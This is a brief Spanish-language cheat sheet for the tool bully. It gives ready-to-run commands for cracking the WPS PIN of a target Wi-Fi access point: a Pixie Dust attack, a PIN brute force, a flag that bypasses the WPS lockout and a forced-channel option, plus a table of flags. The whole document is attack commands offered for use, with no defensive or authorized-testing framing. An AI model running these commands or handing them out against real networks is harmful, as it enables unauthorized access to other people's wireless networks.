# bully — WPS PIN Alternativo

Mejor manejo de WPS Locked que reaver. Usar cuando reaver falla.

```bash
# Pixie Dust
bully wlan0mon -b [BSSID] -d -v 3

# PIN Brute Force
bully wlan0mon -b [BSSID] -v 3

# Ignorar lock temporal
bully wlan0mon -b [BSSID] -L -v 3

# Con canal forzado
bully wlan0mon -b [BSSID] -c 6 -v 3
```

## Flags
```
-b [BSSID]   AP objetivo
-d           Pixie Dust
-L           ignorar WPS lock
-v [1-3]     verbosidad
-c [canal]   canal forzado
-p [PIN]     PIN especifico
```
